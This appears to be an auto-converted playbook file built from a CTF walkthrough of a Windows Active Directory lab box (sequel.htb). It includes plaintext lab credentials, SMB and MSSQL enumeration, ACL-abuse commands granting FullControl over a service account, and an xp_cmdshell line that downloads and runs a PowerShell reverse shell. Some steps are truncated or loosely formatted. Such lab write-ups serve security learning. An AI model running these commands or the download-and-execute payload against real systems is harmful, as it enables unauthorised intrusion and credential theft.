---
id: challenge-walkthrough-dea367
name: Walkthrough (531493)
description: 1,Recon We have gotten the information As is common in real life Windows pentests, you will start this box with credentials for the following account: rose / KxEPkKe6R8su Then we can use this credit ryan:WqSZAF6CysDQbGb3 and winrm to connect the machine evil-winrm -i {target_ip} -u ryan -p WqSZAF6CysDQbGb3 We can use the bloodhound to plan what next 将用户 ryan 设置为用户 ca_svc 的所有者 bloodyAD --host dc01.sequel.htb -d sequel.htb -u ryan -p WqSZAF6CysDQbGb3 set owner ca_svc ryan 为用户 ryan 添加对目标 ca_svc 对象的完全控制权限 dacledit.py -action 'write' -rights 'FullControl' -principal 'ryan' -target 'ca_svc' 'sequel.
category: misc
triggers: [walkthrough, encoding, ctf 11]
tools: [smbclient, evil-winrm]
artifacts: [.xml]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-e205cee2c458
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket, bloodhound]
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-e205cee2c458.json` (`TECH-D8E0231A66A4FD62`)
**Source validation:** `imported`

## When to use

- Walkthrough
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2025-01-12 12:09:34Z) 135/tcp open msrpc Microsoft Windows RPC 139/tcp open netbios-ssn Microsoft Windows netbios-ssn 389/tcp open ldap Microsoft Windows Active Directory LDAP (Domain: sequel.htb0., Site: Default-First-Site-Name) |_ssl-date: 2025-01-12T12:11:08+00:00; 0s from scanner time. | ssl-cert: Subject: commonName=DC01.sequel.htb | Subject Alternative Name: other

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
smbclient -L {target_ip} -U rose -p KxEPkKe6R8su
Password for [WORKGROUP\rose]:

        Sharename       Type      Comment
        ---------       ----      -------
        Accounting Department Disk
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share
        SYSVOL          Disk      Logon server share
        Users           Disk
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to {target_ip} failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available

smbmap

[+] IP: {target_ip}:445 Name: {target_ip}               Status: Authenticated
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        Accounting Department                                   READ ONLY
        ADMIN$                                                  NO ACCESS       Remote Admin
        C$                                                      NO ACCESS       Default share
        IPC$                                                    READ ONLY       Remote IPC
        NETLOGON                                                READ ONLY       Logon server share
        SYSVOL                                                  READ ONLY       Logon server share
        Users                                                   READ ONLY
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
smbclient //{target_ip}/"Accounting Department" -U rose -p KxEPkKe6R8su
Password for [WORKGROUP\rose]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sun Jun  9 06:52:21 2024
  ..                                  D        0  Sun Jun  9 06:52:21 2024
  accounting_2024.xlsx                A    10217  Sun Jun  9 06:14:49 2024
  accounts.xlsx                       A     6780  Sun Jun  9 06:52:07 2024

                6367231 blocks of size 4096. 924765 blocks available

unzip accounts.xlsx -d accounts_extracted
and we can find something interesting from /accounts_extracted/xl

cat sharedStrings.xml

First NameLast NameEmailUsernamePasswordAngelaMartinangela@sequel.htbangela0fwz7Q4mSpurIt99OscarMartinezoscar@sequel.htboscar86LxLBMgEWaKUnBGKevinMalonekevin@sequel.htbkevinMd9Wlq1E5bZnVDVoNULLsa@sequel.htbsaMSSQLP@ssw0rd!
```

### 4. Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** mssqlclient.py -p 1433 sa@sequel.htb -dc-ip {target_ip} Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies Password: [*] Encryption required, switching to TLS [*] ENVCHANGE(DATABASE): Old Value: master, New Value: master [*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english [*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192 [*] INFO(DC01\SQLEXPRESS): Line 1: Changed database context to 'master'. [*] INFO(DC01\SQLEXPRESS): Line 1: Changed language setting to us_

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: enable xp cmdshell use nishang (or whatever you come up with) EXEC xp_cmdshell 'powershell -NoProfile -ExecutionPolicy Bypass -Command "& {IEX(New-Object Net.WebClient).DownloadString(''http://{target_ip}:8000/Invoke-PowerShellTcp.ps1'')}"' Then we get the shell as sequel\sql_svc And From C:\Users\ we found another user ryan

### 6. Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** PS C:\SQL2019\ExpressAdv_ENU> cat sql-Configuration.INI [OPTIONS] ACTION="Install" QUIET="True" FEATURES=SQL INSTANCENAME="SQLEXPRESS" INSTANCEID="SQLEXPRESS" RSSVCACCOUNT="NT Service\ReportServer$SQLEXPRESS" AGTSVCACCOUNT="NT AUTHORITY\NETWORK SERVICE" AGTSVCSTARTUPTYPE="Manual" COMMFABRICPORT="0" COMMFABRICNETWORKLEVEL=""0" COMMFABRICENCRYPTION="0" MATRIXCMBRICKCOMMPORT="0" SQLSVCSTARTUPTYPE="Automatic" FILESTREAMLEVEL="0" ENABLERANU="False" SQLCOLLATION="SQL_Latin1_General_CP1_CI_AS" SQLSVCAC

## Placeholders to review

`WORKGROUP`, `ADMIN`, `IPC`, `NETLOGON`, `SYSVOL`, `SMB1`, `NT_STATUS_RESOURCE_NAME_NOT_FOUND`, `READ`, `ONLY`, `ACCESS`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
